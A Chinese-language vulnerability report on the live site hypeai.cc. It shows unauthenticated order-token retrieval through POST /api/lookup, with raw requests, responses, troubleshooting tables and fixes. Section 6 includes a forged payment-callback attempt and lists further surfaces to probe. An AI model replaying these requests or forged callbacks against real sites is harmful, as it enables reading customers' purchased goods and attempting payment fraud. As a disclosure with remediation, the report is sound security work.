# hypeai.cc POST /api/lookup 零鉴权订单读凭证兑换（订单号 + 下单邮箱 → token）

> 归类：authorization / auth-validate control（授权校验缺失）
> 严重度：medium（需订单号 + 邮箱双知识因子；未支付单无交付内容，故未升 high）
> 实测目标：https://hypeai.cc（nginx + SPA，独立 /admin/login 后台）
> 来源：task#206 / finding_id=1963（verdict=verified，status=confirmed）

## 1. 漏洞模型

站点订单域用「读凭证 token」保护订单页与取货内容（URL 形如 `/order/<no>?t=<token>`），
token 一旦拿到即等于订单的 bearer 凭证。但查询接口 `POST /api/lookup` **不要求任何会话**
（无 Cookie、无 Authorization、无 CSRF），只要提交 `订单号 + 下单邮箱` 就直接把 token 明文回吐。

- 前端注释（app.js）自述该 token 是 "short-lived read credential"，但实测同一 token 在多次独立
  请求中持续有效、未见轮换 —— 实际上是把「知识型双因子」一次性兑换成长期凭证。
- 接口**确实**校验邮箱（错邮箱 404），所以它不是任意订单读取，而是一个
  **凭证兑换 oracle**：知道单号+邮箱即可换 token；两个因子都不可枚举暴破时即为知识凭据泄露面。
- 因此攻击链是：`(订单号, 下单邮箱) 泄露 → POST /api/lookup → token → 订单页/取货内容`。

## 2. 前置条件

| 项 | 要求 |
|---|---|
| 账号/会话 | 无（零 Cookie、零 Authorization、零 Referer） |
| 订单号 | 目标站格式 16 位：`YYMMDD` + 10 位数字，如 `2611110647962242`（示例单号为自建单） |
| 下单邮箱 | 必须是该订单下单时填写的邮箱（错则 404） |
| 网络 | 直连可通即可；用 `curl -k --http1.1 --noproxy '*'`（改写型代理会造成假阴性） |

## 3. 复现步骤（原始请求）

### Step 0 — 建单基线（拿自建单号，同时确认路由与 token 格式）

```http
POST /api/orders HTTP/2
Host: hypeai.cc
Content-Type: application/json
Origin: https://hypeai.cc

{"sku":"36","channel":"alipay","email":"<自有测试邮箱>","contact":"<测试手机号>","agree":true}
```

响应（200）：

```json
{
  "no": "2611110647962242",
  "token": "<REDACTED>",
  "url": "/order/2611110647962242?t=<REDACTED>",
  "redirect": "https://<易支付网关>/submit.php?pid=...&money=113.42&sign=..."
}
```

要点：**建单本身零鉴权**（正常电商常见，不算漏洞点），但它证明 token 就是 24 位 base62 读凭证，
并给出该站订单号位数/格式。

### Step 1 — 主判据：零鉴权换回 token

```http
POST /api/lookup HTTP/2
Host: hypeai.cc
Content-Type: application/json
Origin: https://hypeai.cc

{"no":"2611110647962242","email":"<该单下单邮箱>"}
```

响应（200，实测原文）：

```json
{"url":"/order/2611110647962242?t=<REDACTED>","no":"2611110647962242","token":"<REDACTED>"}
```

判据：**请求不带任何 Cookie/Authorization**，仍拿到完整 token；设计上此处应要求会话、
手机/邮箱验证码，或至少不返回 token 只返回「已发送至邮箱」提示。

### Step 2 — 反证：接口真校验邮箱（排除「空实现 / 任意读」误判）

```http
POST /api/lookup HTTP/2
Host: hypeai.cc
Content-Type: application/json

{"no":"2611110647962242","email":"wrong@example.com"}
```

响应（404）：

```json
{"error":"未找到订单，请核对订单号和邮箱"}
```

判据：同一单号、正确邮箱 200，错邮箱 404 → 校验真实存在，漏洞性质是
「把已有双因子兑换成长期 token」，而非无校验任意读。

### Step 3 — token 有效性 / 不轮换

```http
GET /api/orders/2611110647962242?t=<token> HTTP/2
Host: hypeai.cc
Accept: application/json
```

响应（200）：

```json
{"status":"pending","label":"待支付"}
```

对照：

| 请求 | 结果 |
|---|---|
| 带正确 token | 200 `{"status":"pending","label":"待支付"}` |
| 不带 token | 404 `{"error":"订单不存在"}` |
| 带错误 token | 404 `{"error":"订单不存在"}` |
| 同一 token 多次独立请求 | 持续 200，未见轮换/过期 |

### Step 4 — 取交付内容

浏览器打开 `https://<host>/order/<no>?t=<token>`。订单支付完成后该页展示兑换凭证/成品账号，
即「交付内容」。本环境自建单为未支付 pending，取货区为空，故**读到真实兑换凭证未实测**（见 §6）。

## 4. 判据速查

| 观测 | 结论 |
|---|---|
| `/api/lookup` 200 且 body 含 `token` / `/order/<no>?t=` | 命中（核心判据） |
| `/api/lookup` 404「未找到订单，请核对订单号和邮箱」 | 邮箱/单号不匹配，接口存在且校验生效 → 换正确因子重试 |
| `/api/lookup` 404 / 405 / SPA HTML（text/html） | 路由不存在或站点已改版 → 重新从前端 bundle grep `lookup` |
| `/api/orders/<no>?t=<token>` 200 带 status | token 有效；404 说明 token 错/已被轮换 |
| `POST /api/orders` 200 但无 token 字段 | 版本变化，token 可能只在邮件/轮询中下发 |

## 5. 常见失败原因（假阴性排查）

1. **邮箱不是该单下单邮箱**：必须精确匹配（大小写/前后空格也要留意），否则 404。
2. **订单号位数/前缀错**：hypeai 为 16 位 `YYMMDD+10位`；用错的单号一律 404，看起来像「没漏洞」。
3. **经改写型代理**：平台 mitm 代理可能改写/拦截 JSON 响应 → 全部用 `--noproxy '*'` 或
   `requests(trust_env=False, proxies={})` 直连。
4. **站点已加会话/UAC**：`/api/lookup` 若开始要求 Cookie 或返回 401/403，说明已修，勿再用旧结论。
5. **token 已轮换**：若支付后重新签发 token，旧 token 会 404；此时应重新走 Step 1 取新 token。
6. **单号来源问题**：本页不解决「订单号从哪来」。订单号不是序号自增（YYMMDD+随机），
   常见来源是下单邮件、订单页截图、客服对话、前端埋点/成交播报；未验证的枚举路径不要当结论写。

## 6. 影响边界（如实，勿夸大）

- 本次自建订单为**未支付 pending**，取货区无交付内容，因此「读到真实兑换凭证/成品账号」**未实测**；
  已验证的是「token 可被零鉴权换出且即订单唯一读凭据」这一环。
- 成功条件需同时掌握**订单号 + 下单邮箱**，属双因子知识凭据，故定 medium 而非 high。
  但 token 长期不轮换，一旦两个因子泄露（客服工单、邮箱泄露、订单截图）即可长期读取交付内容。
- 未触发项（同轮测试，供排除干扰）：
  - `POST /api/orders/{no}/mock-pay`（带正确 token）→ 404 `{"error":"不可用"}`：生产已关闭模拟支付。
  - 伪造易支付回调 `GET /api/pay/epay/notify?sign=0000...&trade_status=TRADE_SUCCESS&out_trade_no=<no>`
    → 200 文本 `fail`，订单仍 pending：签名校验生效，无法白嫖发货。
- 未验证面（后续可打）：`/api/lookup` 是否有频控/单号枚举风险；订单支付后 token 是否仍不轮换；
  订单页取货接口是否另有独立鉴权。

## 7. 修复建议

- `/api/lookup` 改为「向订单邮箱发送一次性短链/验证码」，响应不回 token；
- 或要求会话且校验订单归属（userId/email 与登录态一致）；
- 读凭证改为短 TTL + 支付/查看后轮换，并绑定一次性 nonce；
- 对 `/api/lookup` 做单 IP + 单订单的严格频控与告警。